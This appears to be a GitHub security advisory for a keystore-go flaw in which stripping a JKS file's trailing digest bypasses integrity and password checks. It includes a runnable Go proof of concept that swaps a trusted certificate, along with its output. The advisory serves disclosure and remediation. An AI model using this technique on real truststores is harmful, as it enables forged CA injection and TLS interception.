---
id: "ghsa-j282-pjg5-j643"
title: "GHSA-j282-pjg5-j643: keystore-go: Keystore integrity and password verification bypass via stripped trailing digest in Decode()"
aliases:
  - "GHSA-j282-pjg5-j643"
  - "CVE-2026-76101"
order: 79738880
ghsa:
  id: "GHSA-j282-pjg5-j643"
  severity: "HIGH"
  published: "2026-11-19T20:35:35Z"
  modified: "2026-11-19T20:35:35Z"
  ecosystems:
    - "Go"
  packages:
    - "github.com/pavel-v-chernykh/keystore-go"
    - "github.com/pavel-v-chernykh/keystore-go/v3"
  cwes:
    - "CWE-252"
    - "CWE-347"
    - "CWE-354"
---

# GHSA-j282-pjg5-j643: keystore-go: Keystore integrity and password verification bypass via stripped trailing digest in Decode()

| Field | Value |
| --- | --- |
| Advisory | GHSA-j282-pjg5-j643 |
| Aliases | CVE-2026-76101 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N` |
| Weaknesses | [CWE-252](https://cwe.mitre.org/data/definitions/252.html), [CWE-347](https://cwe.mitre.org/data/definitions/347.html), [CWE-354](https://cwe.mitre.org/data/definitions/354.html) |
| Published | 2026-11-19T20:35:35Z |
| Modified | 2026-11-19T20:35:35Z |
| Reviewed by GitHub | 2026-11-19T20:35:35Z |
| Published by NVD | 2026-11-18T22:17:24Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | github.com/pavel-v-chernykh/keystore-go | introduced 0, last_affected 2.1.0 |  |
| Go | github.com/pavel-v-chernykh/keystore-go/v3 | introduced 0, fixed 3.0.0 |  |

## Details

##### Summary
`keystore.Decode()` fails to check the error returned when reading the trailing SHA-1 integrity digest of a JKS keystore. If an attacker removes the final 20 bytes from a `.jks` file, the digest read returns an empty slice and the byte-comparison loop never executes, so `Decode()` returns the parsed keystore with `err == nil`. This defeats both tamper detection and — for certificate-only truststores — the password check itself, allowing an attacker with write access to a keystore file (but without knowledge of the keystore password) to silently inject or replace trusted CA certificates.

##### Details
**Affected versions:** `github.com/pavel-v-chernykh/keystore-go` ≤ `v2.1.0+incompatible` (the final release on this module path).  v3 and v4 releases are not impacted.

In `decoder.go`, function `Decode`, lines 264-272:

```go
computedDigest := ksd.md.Sum(nil)
actualDigest, err := ksd.readBytes(uint32(ksd.md.Size()))
for i := 0; i < len(actualDigest); i++ {
    if actualDigest[i] != computedDigest[i] {
        return nil, ErrInvalidDigest
    }
}

return keyStore, nil
```

Two defects combine here:

1. The `err` returned by `ksd.readBytes(20)` on line 265 is assigned but never inspected.
2. The comparison loop on line 266 is bounded by `len(actualDigest)` rather than `len(computedDigest)`.

`readBytes` (`decoder.go` lines 75-94) reads the requested bytes via `io.ReadFull`; on EOF/short read it returns `(nil, ErrIo)`:

```go
_, err := io.ReadFull(ksd.r, ksd.b[:blockSize])
if err != nil {
    return result, ErrIo
}
```

When the trailing 20-byte digest is absent from the input stream, `actualDigest` is therefore `nil`, `len(actualDigest) == 0`, the `for` loop body never executes, and `Decode()` falls through to `return keyStore, nil`.

The JKS format's only integrity guarantee is this trailing `SHA1(passwordBytes || "Mighty Aphrodite" || body)` digest. For truststores containing only `TrustedCertificateEntry` values it is also the *only* place the password is verified. Consequently:

- An attacker who can modify a `.jks` truststore on disk — but does **not** know the keystore password — can replace or add trusted CA certificates, drop the last 20 bytes of the file, and the consuming Go process will load the forged truststore as valid.
- After the digest is stripped, `Decode()` accepts **any** password, so operators who believe the password gates integrity receive no error even when the wrong password is supplied.

The reference Java `JavaKeyStore` implementation reads the digest with `DataInputStream.readFully` and throws on short read; this Go port diverges from that behaviour.

##### PoC
```
go mod init poc
go get github.com/pavel-v-chernykh/keystore-go@v2.1.0+incompatible
go run .
```

```go
package main

import (
        "bytes"
        "fmt"
        "os"

        keystore "github.com/pavel-v-chernykh/keystore-go"
)

func main() {
        originalCert := []byte("ORIGINAL-TRUSTED-CA-CERTIFICATE")
        evilCert := []byte("EVIL-ATTACKER-CA-CERTIFICATE!!!") // same length

        ks := keystore.KeyStore{
                "trusted-ca": &keystore.TrustedCertificateEntry{
                        Certificate: keystore.Certificate{
                                Type:    "X509",
                                Content: originalCert,
                        },
                },
        }

        var buf bytes.Buffer
        if err := keystore.Encode(&buf, ks, []byte("correct-password")); err != nil {
                panic(err)
        }
        legit := buf.Bytes()
        fmt.Printf("[*] Legitimate keystore: %d bytes (last 20 = SHA-1 digest)\n", len(legit))

        // Sanity: untampered keystore with WRONG password is rejected.
        _, err := keystore.Decode(bytes.NewReader(legit), []byte("wrong-password"))
        fmt.Printf("[*] Decode(legit, wrong-password) -> err=%v  (expected ErrInvalidDigest)\n", err)

        // Attacker: tamper with the certificate, then strip the 20-byte digest.
        tampered := bytes.Replace(append([]byte(nil), legit...), originalCert, evilCert, 1)
        tampered = tampered[:len(tampered)-20] // remove trailing SHA-1 digest entirely

        // 1) Tampered keystore + CORRECT password: integrity check should fail.
        out, err := keystore.Decode(bytes.NewReader(tampered), []byte("correct-password"))
        if err == nil {
                entry := out["trusted-ca"].(*keystore.TrustedCertificateEntry)
                fmt.Printf("\n[BYPASS] Tampered keystore accepted with correct password.\n")
                fmt.Printf("         Trusted cert content: %q\n", entry.Certificate.Content)
        } else {
                fmt.Printf("[ok] tampered keystore rejected: %v\n", err)
                os.Exit(1)
        }

        // 2) Tampered keystore + WRONG password: should also fail.
        out2, err2 := keystore.Decode(bytes.NewReader(tampered), []byte("attacker-does-not-know"))
        if err2 == nil {
                entry := out2["trusted-ca"].(*keystore.TrustedCertificateEntry)
                fmt.Printf("[BYPASS] Tampered keystore accepted with WRONG password.\n")
                fmt.Printf("         Trusted cert content: %q\n", entry.Certificate.Content)
        } else {
                fmt.Printf("[ok] wrong password rejected: %v\n", err2)
                os.Exit(1)
        }
}
```

Expected output:

```
[*] Legitimate keystore: 97 bytes (last 20 = SHA-1 digest)
[*] Decode(legit, wrong-password) -> err=keystore: invalid digest  (expected ErrInvalidDigest)

[BYPASS] Tampered keystore accepted with correct password.
         Trusted cert content: "EVIL-ATTACKER-CA-CERTIFICATE!!!"
[BYPASS] Tampered keystore accepted with WRONG password.
         Trusted cert content: "EVIL-ATTACKER-CA-CERTIFICATE!!!"
```

##### Impact
Any application that uses `keystore.Decode()` to load a JKS truststore and relies on the keystore password for tamper evidence is affected. An attacker who can write to the `.jks` file (local user, compromised deployment artefact, writable config volume, etc.) but does **not** know the keystore password can replace trusted CA certificates undetected. Downstream, this typically enables man-in-the-middle interception of TLS connections that trust the forged CA, compromising confidentiality and integrity of those connections. No authentication to the target application is required beyond file-write access; no user interaction is required.

This defect was fixed in commit `af93effd832cf1aef7794e69c31e1b668e17b851` (2019-09-16, "Update to go1.13"), which added an `if err != nil { return … }` guard after reading the trailing digest and replaced the length-of-actual loop with a full-length `bytes.Compare(actualDigest, computedDigest)`. That commit first shipped in tag **v3.0.0**. There is no fixed release on the bare `github.com/pavel-v-chernykh/keystore-go` module path — every release there (`v1.0.0` through `v2.1.0+incompatible`) predates the fix. The fixed code is available under the successor module paths:

- `github.com/pavel-v-chernykh/keystore-go/v3` ≥ v3.0.0
- `github.com/pavel-v-chernykh/keystore-go/v4` ≥ v4.0.0
- `github.com/pavlo-v-chernykh/keystore-go/v4` ≥ v4.0.0 (repository renamed at v4.4.0; the Go module proxy serves all v4.x under both spellings)

Users of the legacy `v2` module path remain exposed and should migrate to `github.com/pavlo-v-chernykh/keystore-go/v4`.

## References

- WEB: <https://github.com/pavlo-v-chernykh/keystore-go/security/advisories/GHSA-j282-pjg5-j643>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-76101>
- WEB: <https://github.com/pavlo-v-chernykh/keystore-go/commit/af93effd832cf1aef7794e69c31e1b668e17b851>
- PACKAGE: <https://github.com/pavlo-v-chernykh/keystore-go>
- WEB: <https://github.com/pavlo-v-chernykh/keystore-go/releases/tag/v3.0.0>
